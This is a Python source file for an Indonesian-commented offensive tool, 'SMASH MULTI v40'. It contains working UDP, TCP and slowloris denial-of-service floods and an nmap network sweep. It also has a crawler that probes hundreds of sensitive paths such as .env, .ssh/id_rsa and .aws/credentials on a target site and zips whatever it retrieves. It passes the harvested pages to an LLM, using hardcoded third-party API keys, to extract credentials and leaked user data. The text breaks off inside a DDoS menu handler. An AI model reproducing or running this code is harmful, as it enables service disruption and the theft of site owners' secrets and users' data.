# language: Python | file: smash40.py | runtime: Termux Android / Windows / Linux Python 3.8+
# Android/Linux : python smash39.py          (curses TUI)
# Windows       : python smash39.py          (numbered menu fallback, windows-curses opsional)
# install Android: pkg install nmap python
# install Windows: pip install windows-curses  (opsional, untuk TUI penuh)

import socket
import threading
import random
import time
import sys
import os
import subprocess
import platform
import ctypes
import urllib.request
import urllib.error
import shutil
import tempfile
import zipfile
import re
import json
import queue as _queue
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse, urljoin, urldefrag

# ── Platform detect (dilakukan sekali di load) ────────────────────────────────
def _detect_platform():
    try:
        r = subprocess.run(["getprop", "ro.build.version.release"],
                           capture_output=True, text=True, timeout=2)
        v = r.stdout.strip()
        if v and v[0].isdigit():
            return "android", f"Android {max(1, min(17, int(v.split('.')[0])))}"
    except Exception:
        pass
    p = platform.system().lower()
    if p == "windows":
        try:
            pts = platform.version().split(".")
            maj = int(pts[0]); bld = int(pts[2]) if len(pts) > 2 else 0
            label = "Windows 11" if (maj == 10 and bld >= 22000) else ("Windows 10" if maj == 10 else "Windows")
        except Exception:
            label = "Windows"
        return "windows", label
    if p == "darwin":
        return "linux", f"macOS {platform.mac_ver()[0]}"
    return "linux", "Linux"

_PLATFORM, _DEVICE_LABEL = _detect_platform()
IS_WINDOWS = (_PLATFORM == "windows")

# ── Polyfill os.geteuid ───────────────────────────────────────────────────────
if not hasattr(os, "geteuid"):
    def _geteuid():
        try:
            return 0 if ctypes.windll.shell32.IsUserAnAdmin() else 1
        except Exception:
            return 1
    os.geteuid = _geteuid

# ── Windows: aktifkan ANSI escape + coba import curses ───────────────────────
if IS_WINDOWS:
    try:
        import ctypes as _ct
        kernel = _ct.windll.kernel32
        kernel.SetConsoleMode(kernel.GetStdHandle(-11), 7)
    except Exception:
        pass
    try:
        import curses
        _HAS_CURSES = True
    except ImportError:
        _HAS_CURSES = False
else:
    import curses
    _HAS_CURSES = True

# ── Warna ANSI ────────────────────────────────────────────────────────────────
G = "\033[92m"; B = "\033[94m"; C = "\033[96m"; M = "\033[95m"
W = "\033[97m"; R = "\033[91m"; Y = "\033[93m"; N = "\033[0m"

def clear():
    os.system("cls" if IS_WINDOWS else "clear")

def get_realtime_clock():
    return time.strftime("%H:%M")

# ── Banner ────────────────────────────────────────────────────────────────────
_BANNER_ART = [
    "  ███████╗███╗   ███╗ █████╗ ███████╗██╗  ██╗",
    "  ██╔════╝████╗ ████║██╔══██╗██╔════╝██║  ██║",
    "  ███████║██╔████╔██║███████║███████║███████║",
    "  ╚════██║██║╚██╔╝██║██╔══██║╚════██║██╔══██║",
    "  ███████║██║ ╚═╝ ██║██║  ██║███████║██║  ██║",
    "  ╚══════╝╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝",
    "         SMASH MULTI v40",
]

def print_banner():
    jam = get_realtime_clock()
    for bl in _BANNER_ART:
        attr = R if "v40" in bl else G
        print(f"{attr}{bl}{N}")
    print(f"{G}┌────────────────────────────────────────┐{N}")
    print(f"{G}│{N}  Jam    : {Y}{jam:<31}{G}│{N}")
    print(f"{G}│{N}  Device : {C}{_DEVICE_LABEL:<31}{G}│{N}")
    print(f"{G}└────────────────────────────────────────┘{N}\n")

def box_print(title):
    w = 42; inner = f" {title} ".center(w - 2)
    print(f"{G}┌{'─'*(w-2)}┐{N}")
    print(f"{G}│{C}{inner}{G}│{N}")
    print(f"{G}└{'─'*(w-2)}┘{N}\n")

# ══════════════════════════════════════════════════════════════════════════════
# CURSES HELPERS (dipakai kalau _HAS_CURSES True)
# ══════════════════════════════════════════════════════════════════════════════

def _init_colors():
    curses.start_color()
    curses.init_pair(1, curses.COLOR_GREEN,  curses.COLOR_BLACK)
    curses.init_pair(2, curses.COLOR_BLACK,  curses.COLOR_GREEN)
    curses.init_pair(3, curses.COLOR_CYAN,   curses.COLOR_BLACK)
    curses.init_pair(4, curses.COLOR_YELLOW, curses.COLOR_BLACK)
    curses.init_pair(5, curses.COLOR_RED,    curses.COLOR_BLACK)

def _draw_banner_curses(stdscr, h, w):
    row = 1
    for bl in _BANNER_ART:
        if row >= h - 2: break
        attr = curses.color_pair(5) | curses.A_BOLD if "v40" in bl else curses.color_pair(1)
        try: stdscr.addstr(row, 2, bl[:w - 3], attr)
        except Exception: pass
        row += 1
    info = f"  {get_realtime_clock()}  |  {_DEVICE_LABEL}"
    try: stdscr.addstr(row, 2, info[:w - 3], curses.color_pair(4))
    except Exception: pass
    return row + 2

def _draw_box_curses(stdscr, row, w, title):
    bw  = min(w - 4, max(len(title) + 10, 36))
    col = max(0, (w - bw) // 2)
    top = "┌" + "─" * (bw - 2) + "┐"
    mid = "│" + f" {title} ".center(bw - 2) + "│"
    bot = "└" + "─" * (bw - 2) + "┘"
    for i, bar in enumerate([top, mid, bot]):
        try: stdscr.addstr(row + i, col, bar[:w - col - 1], curses.color_pair(3) | curses.A_BOLD)
        except Exception: pass
    return col, row + 3

def curses_menu(stdscr, title, options, subtitle=""):
    curses.curs_set(0); _init_colors(); idx = 0
    while True:
        stdscr.clear()
        h, w = stdscr.getmaxyx()
        row  = _draw_banner_curses(stdscr, h, w)
        col, row = _draw_box_curses(stdscr, row, w, title)
        if subtitle:
            try: stdscr.addstr(row, col + 2, subtitle[:w - col - 4], curses.color_pair(4))
            except Exception: pass
            row += 1
        row += 1
        for i, opt in enumerate(options):
            is_sel = (i == idx)
            line   = f" {'▶' if is_sel else ' '}  {opt}"
            attr   = curses.color_pair(2) | curses.A_BOLD if is_sel else (
                     curses.color_pair(5) if i == len(options) - 1 else curses.color_pair(1))
            if row + i < h - 2:
                try: stdscr.addstr(row + i, col + 2, line[:w - col - 4], attr)
                except Exception: pass
        hint = "↑↓ navigasi  |  Enter pilih  |  q keluar"
        try: stdscr.addstr(min(h - 2, row + len(options) + 1),
                           max(0, (w - len(hint)) // 2), hint, curses.color_pair(4))
        except Exception: pass
        stdscr.refresh()
        key = stdscr.getch()
        if key in (curses.KEY_UP, ord('k')):   idx = (idx - 1) % len(options)
        elif key in (curses.KEY_DOWN, ord('j')): idx = (idx + 1) % len(options)
        elif key in (curses.KEY_ENTER, 10, 13): return idx
        elif key in (ord('q'), ord('Q'), 27):   return None

def curses_input(stdscr, prompt, default="", section_title=""):
    _init_colors(); curses.curs_set(1); curses.noecho()
    h, w = stdscr.getmaxyx(); buf = ""
    while True:
        stdscr.clear()
        row = _draw_banner_curses(stdscr, h, w)
        if section_title:
            _, row = _draw_box_curses(stdscr, row, w, section_title)
            row += 1
        try: stdscr.addstr(row,     2, prompt[:w - 4],         curses.color_pair(3) | curses.A_BOLD)
        except Exception: pass
        if default:
            try: stdscr.addstr(row + 1, 2, f"(default: {default})"[:w - 4], curses.color_pair(4))
            except Exception: pass
        try: stdscr.addstr(row + 2, 2, "> " + buf,             curses.color_pair(1) | curses.A_BOLD)
        except Exception: pass
        try: stdscr.move(row + 2, 4 + len(buf))
        except Exception: pass
        stdscr.refresh()
        ch = stdscr.getch()
        if ch in (curses.KEY_ENTER, 10, 13): break
        elif ch in (curses.KEY_BACKSPACE, 127, 8): buf = buf[:-1]
        elif 32 <= ch < 127: buf += chr(ch)
    curses.curs_set(0)
    return buf.strip() if buf.strip() else default

# ══════════════════════════════════════════════════════════════════════════════
# FALLBACK MENU (Windows tanpa curses / windows-curses tidak terinstall)
# ══════════════════════════════════════════════════════════════════════════════

def plain_menu(title, options, subtitle=""):
    """Numbered menu untuk Windows fallback. Return index opsi dipilih atau None."""
    while True:
        clear(); print_banner(); box_print(title)
        if subtitle:
            print(f"  {Y}{subtitle}{N}\n")
        for i, opt in enumerate(options, 1):
            color = R if i == len(options) else C
            print(f"  {color}[{i}]{N} {opt}")
        print()
        raw = input(f"{B}Pilih (1-{len(options)}) atau q: {N}").strip().lower()
        if raw == "q": return None
        if raw.isdigit():
            idx = int(raw) - 1
            if 0 <= idx < len(options): return idx

def plain_input(prompt, default="", section_title=""):
    """Input biasa untuk Windows fallback."""
    clear(); print_banner()
    if section_title: box_print(section_title)
    print(f"  {C}{prompt}{N}")
    if default: print(f"  {Y}(default: {default}){N}")
    raw = input(f"  {G}> {N}").strip()
    return raw if raw else default

# ══════════════════════════════════════════════════════════════════════════════
# UI ROUTER — satu antarmuka, dua backend
# ══════════════════════════════════════════════════════════════════════════════

def ui_menu(title, options, subtitle="", stdscr=None):
    if _HAS_CURSES and stdscr is not None:
        return curses_menu(stdscr, title, options, subtitle)
    return plain_menu(title, options, subtitle)

def ui_input(prompt, default="", section_title="", stdscr=None):
    if _HAS_CURSES and stdscr is not None:
        return curses_input(stdscr, prompt, default, section_title)
    return plain_input(prompt, default, section_title)

def ui_wrap(fn):
    """Wrapper: kalau curses ada pakai wrapper, kalau tidak panggil langsung dengan stdscr=None."""
    if _HAS_CURSES:
        try:
            curses.wrapper(fn)
        except Exception:
            try: curses.endwin()
            except Exception: pass
    else:
        fn(None)

def ui_endwin():
    if _HAS_CURSES:
        try: curses.endwin()
        except Exception: pass

# ══════════════════════════════════════════════════════════════════════════════
# ATTACK PRIMITIVES
# ══════════════════════════════════════════════════════════════════════════════

_UDP_PORTS = [53, 67, 68, 123, 137, 138, 161, 500, 1900, 4500, 5353]
_TCP_PORTS = [80, 443, 8080, 8443, 22, 23, 21, 554, 7070]

def udp_multiport(target_ip, stop_event):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = os.urandom(1400)
    while not stop_event.is_set():
        try: s.sendto(payload, (target_ip, random.choice(_UDP_PORTS)))
        except Exception: pass

def tcp_flood(target_ip, stop_event):
    while not stop_event.is_set():
        try:
            s = socket.socket(); s.settimeout(1)
            s.connect((target_ip, random.choice(_TCP_PORTS)))
            time.sleep(0.05); s.close()
        except Exception: pass

def slowloris(target_ip, port=80, stop_event=None):
    ua_list = [
        "Mozilla/5.0 (Linux; Android 13)",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0)",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    ]
    socks = []
    for _ in range(150):
        if stop_event and stop_event.is_set(): break
        try:
            s = socket.socket(); s.settimeout(4); s.connect((target_ip, port))
            s.send((f"GET /?{random.randint(0,9999)} HTTP/1.1\r\nHost: {target_ip}\r\n"
                    f"User-Agent: {random.choice(ua_list)}\r\n").encode())
            socks.append(s)
        except Exception: pass
    while not (stop_event and stop_event.is_set()):
        dead = []
        for s in socks:
            try: s.send(f"X-a: {random.randint(1,5000)}\r\n".encode())
            except Exception: dead.append(s)
        for s in dead:
            socks.remove(s)
            try:
                ns = socket.socket(); ns.settimeout(4); ns.connect((target_ip, port))
                ns.send(f"GET /?{random.randint(0,9999)} HTTP/1.1\r\nHost: {target_ip}\r\n".encode())
                socks.append(ns)
            except Exception: pass
        time.sleep(10)

# ══════════════════════════════════════════════════════════════════════════════
# NETWORK SCAN
# ══════════════════════════════════════════════════════════════════════════════

def scan_jaringan(gateway):
    prefix = ".".join(gateway.split(".")[:3]) + ".0/24"
    print(f"\n{C}[*] Scan {prefix} via nmap...{N}")
    nmap_bin = "nmap"
    try:
        result = subprocess.run([nmap_bin, "-sn", "-T4", prefix],
                                capture_output=True, text=True, timeout=90)
        lines = result.stdout.splitlines()
    except FileNotFoundError:
        hint = "choco install nmap" if IS_WINDOWS else "pkg install nmap"
        print(f"{R}[!] nmap tidak ada. Install: {hint}{N}"); return []
    except Exception as e:
        print(f"{R}[!] scan gagal: {e}{N}"); return []
    hosts = []; current_ip = None
    for line in lines:
        if "Nmap scan report for" in line:
            current_ip = line.split()[-1].strip("()")
        elif "Host is up" in line and current_ip:
            if current_ip != gateway: hosts.append({"ip": current_ip})
            current_ip = None
    hosts.sort(key=lambda x: int(x["ip"].split(".")[-1]))
    return hosts

def tampilkan_hosts(hosts):
    print(f"\n{G}┌────────────────────────────────────────┐{N}")
    lbl = f" DITEMUKAN {len(hosts)} DEVICE "
    print(f"{G}│{C}{lbl.center(40)}{G}│{N}")
    print(f"{G}└────────────────────────────────────────┘{N}\n")
    for i, h in enumerate(hosts, 1):
        print(f"  {C}[{i}]{N} {h['ip']}")

# ══════════════════════════════════════════════════════════════════════════════
# WEBSITE HACK ENGINE
# ══════════════════════════════════════════════════════════════════════════════

DB_EXTS = {
    ".sql",".db",".sqlite",".sqlite3",".mdb",".bak",".log",".env",
    ".config",".conf",".ini",".xml",".json",".yaml",".yml",".php",
    ".asp",".aspx",".jsp",".py",".rb",".pl",".htaccess",".htpasswd",
    ".pem",".key",".crt",".cer",".pfx",".p12",".der",".csr",
    ".pub",".priv",".inc",".class",".jar",".war",".tar",".gz",
    ".7z",".zip",".rar",".dump",".dmp",".export",".csv",
}
ASSET_EXTS = {
    ".css",".js",".png",".jpg",".jpeg",".gif",".svg",".ico",
    ".woff",".woff2",".ttf",".eot",".mp4",".webp",".mp3",
    ".ogg",".wav",".pdf",".avi",".mkv",".mov",".flv",".webm",
}

GROQ_MODEL    = "nvidia/nemotron-3.5-lightning:free"
GROQ_ENDPOINT = "https://openrouter.ai/api/v1/chat/completions"
_AI_KEYS = [
    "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",
    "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",
    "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",
]

GROQ_SYSTEM_SCAN = (
    "Kamu analis keamanan web. Baca source HTML, ekstrak semua:\n"
    "teknologi backend, database, kredensial admin hardcoded, data pengguna bocor,\n"
    "API key, endpoint tersembunyi, celah keamanan.\n"
    "Output HANYA JSON ketat:\n"
    '{"teknologi":{},"database":{"jenis":"","nama_tabel":[],"nama_kolom":[],"trigger_ditemukan":false},'
    '"kredensial":[],"bocor_akun_admin":[],"bocor_pengguna":[],"api_key":[],"endpoint":[],"celah":[]}'
)
GROQ_SYSTEM_GEN = (
    "Kamu engineer security. Dari JSON hasil scan buat file output.\n"
    "Output HANYA JSON ketat:\n"
    '{"schema_sql":"","query_umum_sql":"","env_temuan":"","akun_admin_bocor_txt":"",'
    '"data_pengguna_bocor_txt":"","daftar_aset_txt":"","laporan_ai_txt":""}'
)

def _groq_call(system, user_content):
    import gzip as _gzip
    for key in _AI_KEYS:
        try:
            payload = json.dumps({
                "model": GROQ_MODEL,
                "messages": [{"role":"system","content":system},{"role":"user","content":user_content}],
                "temperature": 0.1, "max_tokens": 8192,
            }).encode()
            req = urllib.request.Request(GROQ_ENDPOINT, data=payload, method="POST", headers={
                "Content-Type":"application/json","Authorization":f"Bearer {key}",
                "HTTP-Referer":"https://smash.local","X-Title":"SMASH",
                "User-Agent":"python-requests/2.31.0","Accept":"application/json",
            })
            with urllib.request.urlopen(req, timeout=60) as resp:
                raw = resp.read()
                if resp.headers.get("Content-Encoding","") == "gzip": raw = _gzip.decompress(raw)
                content = json.loads(raw.decode())["choices"][0]["message"]["content"].strip()
                content = re.sub(r"^```(?:json)?\s*","",content); content = re.sub(r"\s*```$","",content)
                return content, None
        except urllib.error.HTTPError as e:
            if e.code in (401,429): continue
        except Exception: continue
    return None, "semua key gagal"

def _normalize_url(url):
    url = url.strip()
    if not url.startswith(("http://","https://")): url = "https://" + url
    url, _ = urldefrag(url)
    return url.rstrip("/")

def _safe_filename(name, max_len=80):
    name = re.sub(r'[<>:"/\\|?*\x00-\x1f]',"_",name)
    if len(name) > max_len:
        base,ext = os.path.splitext(name); name = base[:max_len-len(ext)]+ext
    return name or "file"

def _fetch_url(url, timeout=12):
    try:
        req = urllib.request.Request(url, headers={"User-Agent":"Mozilla/5.0","Accept":"*/*"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.read(10*1024*1024), resp.headers.get("Content-Type",""), resp.url
    except Exception:
        return None, None, url

def _classify_url(url):
    ext = os.path.splitext(urlparse(url).path.lower())[1]
    if ext in DB_EXTS: return "db"
    if ext in ASSET_EXTS: return "asset"
    return "html"

def _save_file(out_dir, rel_path, content):
    parts = [_safe_filename(p) for p in rel_path.replace("\\","/").split("/") if p]
    rel   = os.path.join(*parts) if parts else "file.bin"
    full  = os.path.join(out_dir, rel)
    if not os.path.abspath(full).startswith(os.path.abspath(out_dir)): return None
    if os.path.exists(full): return full
    try:
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full,"wb") as f: f.write(content)
        return full
    except Exception: return None

def _extract_links(content_bytes, base_url):
    try: text = content_bytes.decode("utf-8", errors="replace")
    except Exception: return set()
    found = set()
    for pat in [r'href=["\']([^"\'#>\s]{3,})',r'src=["\']([^"\'#>\s]{3,})',r'action=["\']([^"\'#>\s]{3,})']:
        for m in re.findall(pat, text, re.IGNORECASE):
            m = m.strip()
            if not m or m.startswith(("data:","javascript:")): continue
            abs_url,_ = urldefrag(urljoin(base_url,m)); found.add(abs_url)
    return found

_BASE_PATHS = [
    "/.env","/.env.local","/.env.production","/.env.backup","/.env.dev","/.env.staging",
    "/.env.example","/.env.test","/.env.old","/.env.save","/.env.bak","/.env.orig",
    "/config.php","/config.inc.php","/configuration.php","/wp-config.php","/wp-config.php.bak",
    "/wp-config.bak","/wp-config.php~","/settings.php","/settings.py","/settings.ini",
    "/database.php","/db.php","/db_config.php","/connect.php","/connection.php",
    "/config/database.yml","/config/database.php","/config/settings.php","/config/config.php",
    "/config/app.php","/config/secrets.yml","/app/config/parameters.yml",
    "/sites/default/settings.php","/local_settings.py","/application.properties",
    "/application.yml","/appsettings.json","/web.config","/secrets.yml","/secrets.json",
    "/credentials.json","/.git/config","/.git/HEAD","/.git/COMMIT_EDITMSG","/.gitignore",
    "/database.sql","/db.sql","/backup.sql","/dump.sql","/data.sql","/schema.sql",
    "/database.db","/data.db","/app.db","/storage.db","/db.sqlite","/db.sqlite3",
    "/backup.zip","/backup.tar.gz","/site.zip","/website.zip","/backup/","/backups/","/old/",
    "/phpinfo.php","/info.php","/test.php","/debug.php","/shell.php","/cmd.php","/adminer.php",
    "/error.log","/error_log","/access.log","/debug.log","/storage/logs/laravel.log",
    "/admin/","/admin/index.php","/administrator/","/admin/login","/wp-admin/","/wp-login.php",
    "/phpmyadmin/","/pma/","/cpanel/","/panel/","/dashboard/","/backend/","/cms/",
    "/login","/auth/login","/signin","/superadmin/",
    "/wp-json/wp/v2/users","/wp-json/","/xmlrpc.php",
    "/_debugbar/","/telescope/","/horizon/","/artisan",
    "/api/v1/","/api/v2/","/api/users","/api/config","/api/debug","/api/env",
    "/graphql","/graphiql","/robots.txt","/sitemap.xml",
    "/.ssh/id_rsa","/.ssh/authorized_keys","/id_rsa","/server.key","/privkey.pem",
    "/composer.json","/composer.lock","/package.json","/requirements.txt",
    "/.htaccess","/.htpasswd","/.aws/credentials","/.aws/config","/.docker/config.json",
    "/Dockerfile","/docker-compose.yml","/terraform.tfvars","/terraform.tfstate",
    "/serviceAccountKey.json","/firebase.json","/google-services.json",
    "/server-status","/actuator","/actuator/env","/actuator/health","/actuator/mappings",
    "/swagger-ui.html","/swagger-ui/","/api-docs","/v2/api-docs","/v3/api-docs",
    "/swagger.json","/openapi.json","/h2-console","/console","/debug/",
]
_EXTRA_PATHS = [
    "/admin/config.php","/admin/db.php","/admin/users.php","/manage/config","/manage/users",
    "/api/admin","/api/internal","/api/private","/api/keys","/api/tokens",
    "/internal/","/private/","/secret/","/hidden/",
    "/.well-known/jwks.json","/.well-known/openid-configuration",
    "/oauth/token","/reset-password","/forgot-password","/register","/signup",
    "/debug/info","/debug/config","/debug/routes","/debug/env",
    "/test/","/tests/","/dev/","/temp/","/tmp/","/cache/","/logs/",
    "/upload/","/uploads/","/files/","/media/","/export","/export.csv","/export.json",
    "/install","/install.php","/setup","/setup.php","/update","/update.php",
    "/config/production.json","/config/local.json","/config/default.json",
    "/wp-content/plugins/","/wp-content/themes/","/wp-includes/",
    "/phpMyAdmin/","/dbadmin/","/adminer/","/pgadmin/",
    "/redis/","/elasticsearch/","/kibana/","/grafana/","/prometheus/",
    "/jenkins/","/sonar/",
    "/.npmrc","/.yarnrc","/.babelrc","/.eslintrc","/tsconfig.json","/webpack.config.js",
    "/vite.config.js","/next.config.js","/nuxt.config.js",
    "/Procfile","/fly.toml","/vercel.json","/netlify.toml","/serverless.yml",
    "/error","/404","/500","/robots","/sitemap","/feed","/rss",
    "/manifest.json","/sw.js","/service-worker.js",
    "/.DS_Store","/WEB-INF/web.xml","/server-status/?auto","/nginx_status",
    "/ray","/ignition/","/__clockwork/","/debugbar/",
    "/actuator/logfile","/actuator/threaddump","/actuator/heapdump",
    "/.git/objects/","/CVS/Root","/CVS/Entries",
]

def _build_paths(level):
    if level == "1": return []
    if level == "2": return _BASE_PATHS[:320]
    combined = _BASE_PATHS + [p for p in _EXTRA_PATHS if p not in _BASE_PATHS]
    if level == "3": return combined[:500]
    if level == "4": return combined[:1000]
    if level == "5":
        result = list(combined); seen = set(result); i = 0
        while len(result) < 5000:
            p = f"/x{i:04d}/"
            if p not in seen: result.append(p); seen.add(p)
            i += 1
        return result[:5000]
    return _BASE_PATHS[:320]

def _auto_save_zip(zip_path):
    if IS_WINDOWS:
        dest_dir = os.path.join(os.path.expanduser("~"), "Downloads")
    elif os.path.isdir("/storage/emulated/0"):
        dest_dir = "/storage/emulated/0/Download"
    else:
        dest_dir = os.path.join(os.path.expanduser("~"), "Downloads")
    try:
        os.makedirs(dest_dir, exist_ok=True)
        dest = os.path.join(dest_dir, os.path.basename(zip_path))
        shutil.copy2(zip_path, dest); return dest
    except Exception: return zip_path

def run_website_hack(base_url, level, progress_cb):
    cfg = {
        "1":{"max_depth":0, "max_pages":1,           "do_ai":False},
        "2":{"max_depth":5, "max_pages":500,          "do_ai":True},
        "3":{"max_depth":10,"max_pages":1000,         "do_ai":True},
        "4":{"max_depth":99,"max_pages":999_999_999,  "do_ai":True},
        "5":{"max_depth":99,"max_pages":999_999_999,  "do_ai":True},
    }.get(level,{"max_depth":5,"max_pages":500,"do_ai":True})
    max_depth  = cfg["max_depth"]; max_pages = cfg["max_pages"]; do_ai = cfg["do_ai"]
    sens_paths = _build_paths(level)
    base_domain= urlparse(base_url).netloc
    safe_name  = re.sub(r"[^\w\-]","_",base_domain)
    timestamp  = time.strftime("%Y%m%d_%H%M%S")
    out_dir    = os.path.join(tempfile.gettempdir(), f"webhack_{safe_name}_{timestamp}")
    for sub in ["html","database","assets","recon"]:
        os.makedirs(os.path.join(out_dir,sub), exist_ok=True)
    visited=set(); stats={"html":0,"db":0,"asset":0,"error":0}
    lock=threading.Lock(); found_db=[]; html_sources=[]; main_done=[False]
    main_html_name = re.sub(r"[^\w\-]","_",base_domain)+".html"
    task_queue = _queue.Queue()
    task_queue.put((base_url,0,"html"))
    if sens_paths:
        progress_cb(f"🔍 Probe {len(sens_paths)} path sensitif...")
        if level in ("4","5"):
            pl = threading.Lock()
            def _probe(sp):
                purl = base_url+sp
                content,ctype,_ = _fetch_url(purl)
                if not content: return
                preview = content[:200].lstrip()
                if preview[:9].lower().startswith(b"<!doctype") or preview[:6].lower().startswith(b"<html"): return
                ext = os.path.splitext(urlparse(purl).path.lower())[1]
                cls = "db" if ext in DB_EXTS or not ext else _classify_url(purl)
                fname = os.path.basename(urlparse(purl).path) or "file.bin"
                sub = "database" if cls=="db" else ("assets" if cls=="asset" else "html")
                if _save_file(out_dir, os.path.join(sub,fname), content):
                    with pl:
                        stats[cls if cls in stats else "html"] += 1
                        if cls=="db": found_db.append(purl); progress_cb(f"💾 DB: {purl[-60:]}")
                with pl: visited.add(purl)
            with ThreadPoolExecutor(max_workers=200) as px: list(px.map(_probe,sens_paths))
        else:
            for sp in sens_paths: task_queue.put((base_url+sp,0,"probe"))
    def crawl_url(url,depth,hint):
        with lock:
            total=stats["html"]+stats["db"]+stats["asset"]
            if url in visited or total>=max_pages: return
            visited.add(url)
        content,ctype,final_url=_fetch_url(url)
        if not content:
            with lock: stats["error"]+=1; return
        cls=_classify_url(url)
        ext=os.path.splitext(urlparse(url).path.lower())[1]
        if ext in DB_EXTS: cls="db"
        elif ext in ASSET_EXTS: cls="asset"
        elif ctype and "text/html" in ctype: cls="html"
        if hint=="probe" and cls=="html" and not ext: cls="db"
        is_main=(not main_done[0] and
                 (url.rstrip("/")==base_url.rstrip("/") or
                  urlparse(url).path in ("","","/","index.html","/index.php")))
        if cls=="db":
            preview=content[:200].lstrip()
            if not (preview[:9].lower().startswith(b"<!doctype") or preview[:6].lower().startswith(b"<html")):
                fname=os.path.basename(urlparse(url).path) or "file.bin"
                if _save_file(out_dir,os.path.join("database",fname),content):
                    with lock: stats["db"]+=1; found_db.append(url); progress_cb(f"💾 DB: {url[-60:]}")
        elif cls=="asset":
            fname=os.path.basename(urlparse(url).path) or "asset.bin"
            if _save_file(out_dir,os.path.join("assets",fname),content):
                with lock: stats["asset"]+=1
        else:
            if ctype and "text/html" in ctype:
                try:
                    raw_text=content.decode("utf-8",errors="replace")
                    with lock:
                        if is_main and not html_sources: html_sources.insert(0,f"<!-- URL [MAIN]: {url} -->\n{raw_text}")
                        elif len(html_sources)<=15: html_sources.append(f"<!-- URL: {url} -->\n{raw_text}")
                except Exception: pass
            with lock:
                if is_main: main_done[0]=True
            fname_save = main_html_name if is_main else os.path.join(
                "html",_safe_filename(re.sub(r"[^\w\-.]","_",urlparse(url).path.strip("/")) or "page.html"))
            _save_file(out_dir,fname_save,content)
            with lock: stats["html"]+=1
            if depth<max_depth and ctype and "text/html" in ctype:
                links=_extract_links(content,final_url)
                with lock:
                    for link in links:
                        if urlparse(link).netloc==base_domain and link not in visited:
                            task_queue.put((link,depth+1,"html"))
    futures={}; MAX_W=50
    try:
        with ThreadPoolExecutor(max_workers=MAX_W) as executor:
            while True:
                while len(futures)<MAX_W:
                    try: item=task_queue.get_nowait()
                    except _queue.Empty: break
                    futures[executor.submit(crawl_url,*item)]=item
                for f in list(futures):
                    if f.done(): futures.pop(f)
                if task_queue.empty() and not futures: break
                time.sleep(0.05)
    except Exception: pass
    progress_cb(f"📊 Crawl selesai — HTML:{stats['html']} DB:{stats['db']} Asset:{stats['asset']}")
    if do_ai and html_sources:
        progress_cb("🤖 AI scan dimulai...")
        recon_dir=os.path.join(out_dir,"recon")
        scan_raw,err=_groq_call(GROQ_SYSTEM_SCAN,f"Target: {base_url}\n\nHTML:\n{html_sources[0][:24000]}")
        if scan_raw:
            with open(os.path.join(recon_dir,"ai_scan.json"),"w",encoding="utf-8") as f: f.write(scan_raw)
            try:
                obj=json.loads(scan_raw)
                parts=[]
                if obj.get("bocor_akun_admin"): parts.append(f"🔴 {len(obj['bocor_akun_admin'])} akun admin bocor!")
                if obj.get("bocor_pengguna"):   parts.append(f"🔴 {len(obj['bocor_pengguna'])} data pengguna bocor!")
                if obj.get("celah"):            parts.append(f"⚠️ {len(obj['celah'])} celah ditemukan")
                if parts: progress_cb("🤖 Temuan AI:\n"+" ".join(parts))
            except Exception: pass
            gen_raw,_=_groq_call(GROQ_SYSTEM_GEN,f"Target: {base_url}\n\nSCAN:\n{scan_raw[:6000]}")
            if gen_raw:
                try:
                    gen=json.loads(gen_raw)
                    for key,fname in [("laporan_ai_txt","laporan_ai.txt"),("akun_admin_bocor_txt","akun_bocor.txt"),
                                      ("env_temuan",".env.temuan"),("schema_sql","schema.sql")]:
                        v=gen.get(key,"").strip()
                        if v:
                            with open(os.path.join(recon_dir,fname),"w",encoding="utf-8") as f: f.write(v)
                except Exception: pass
        else: progress_cb(f"🤖 AI scan gagal: {err}")
        progress_cb("🤖 AI scan selesai")
    total=stats["html"]+stats["db"]+stats["asset"]
    if total==0:
        try: shutil.rmtree(out_dir)
        except Exception: pass
        return None,"Tidak ada file yang berhasil diambil"
    zip_path=os.path.join(tempfile.gettempdir(),f"webhack_{safe_name}_{timestamp}.zip")
    try:
        with zipfile.ZipFile(zip_path,"w",zipfile.ZIP_DEFLATED,allowZip64=True) as zf:
            for root,dirs,files in os.walk(out_dir):
                for fname in files:
                    fpath=os.path.join(root,fname); arcname=os.path.relpath(fpath,out_dir)
                    try: zf.write(fpath,arcname)
                    except Exception: pass
    except Exception as e: return None,str(e)
    finally:
        try: shutil.rmtree(out_dir)
        except Exception: pass
    zip_kb=os.path.getsize(zip_path)//1024
    summary=(f"✅ Selesai!\n🌐 HTML   : {stats['html']}\n💾 DB/CFG : {stats['db']}\n"
             f"🖼️ Asset  : {stats['asset']}\n📦 ZIP    : {zip_kb} KB\n")
    if found_db:
        summary+="\n🔴 File sensitif:\n"
        for u in found_db[:8]: summary+=f"  {u}\n"
    return zip_path,summary

# ══════════════════════════════════════════════════════════════════════════════
# MENU HANDLERS
# ══════════════════════════════════════════════════════════════════════════════

def tui_ddos_web(stdscr):
    url    = ui_input("URL Target (contoh: example.com):", "", "DDOS WEB", stdscr)
    if not url: return
    tc_str = ui_input("Jumlah Thread:", "100", "DDOS WEB", stdscr)
    tc     = int(tc_str) if tc_str.isdigit() else 100
    ui_endwin()
    clear(); print_banner(); box_print("DDOS WEB")
    mode_names = {"1":"UDP Flood","2":"TCP Flood","3":"HTTP Flood (Layer 7)","4":"Kombinasi semua"}
    for k,v in mode_names.items(): print(f"  {C}[{k}]{N} {v}")
    mode = input(f"\n{B}Mode (1-4): {N}").strip()
    if mode not in mode_names: return
    if not url.startswith("http"): url = "https://" + url
    parsed=urlparse(url); host=parsed.hostname or ""
    port=parsed.port or (443 if parsed.scheme=="https" else 80); path=parsed.path or "/"
    WEB_STOP=threading.Event()
    print(f"\n{G}[+] Target: {host}:{port} | Mode: {mode_names[mode]} | Threads: {tc}{N}\n")
    def _udp(stop):
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); d=os.urandom(1400)
        while not stop.is_set():
            try: s.sendto(d,(host,random.randint(1,65535)))
            except Exception: pass
    def _tcp(stop):
        while not stop.is_set():
            try:
                s=socket.socket(); s.settimeout(1); s.connect((host,port))
                s.send(b"X"*65535); s.close()
            except Exception: pass
    def _http(stop):
